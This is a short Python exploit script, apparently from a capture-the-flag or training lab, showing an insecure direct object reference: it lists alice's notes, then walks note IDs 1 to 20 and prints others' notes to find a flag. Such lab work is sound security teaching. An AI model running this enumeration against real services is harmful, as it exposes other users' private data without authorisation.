"""26 IDOR: object IDs in the URL, no ownership check."""
import requests
from common import BASE, step, show, find_flag, done

H = {"Authorization": "Bearer alice-token"}
step("Our own notes")
mine = requests.get(f"{BASE}/idor/api/me/notes", headers=H).json()
show("mine", mine)
show("note 7", requests.get(f"{BASE}/idor/api/notes/7", headers=H).json())
step("IDs are small integers. Enumerate 1..20 and keep anything not owned by us")
flag = None
for i in range(1, 21):
    r = requests.get(f"{BASE}/idor/api/notes/{i}", headers=H)
    if r.status_code == 200 and r.json()["owner"] != "alice":
        show(f"note {i}", r.json())
        flag = flag or find_flag(r.text)
done(flag)
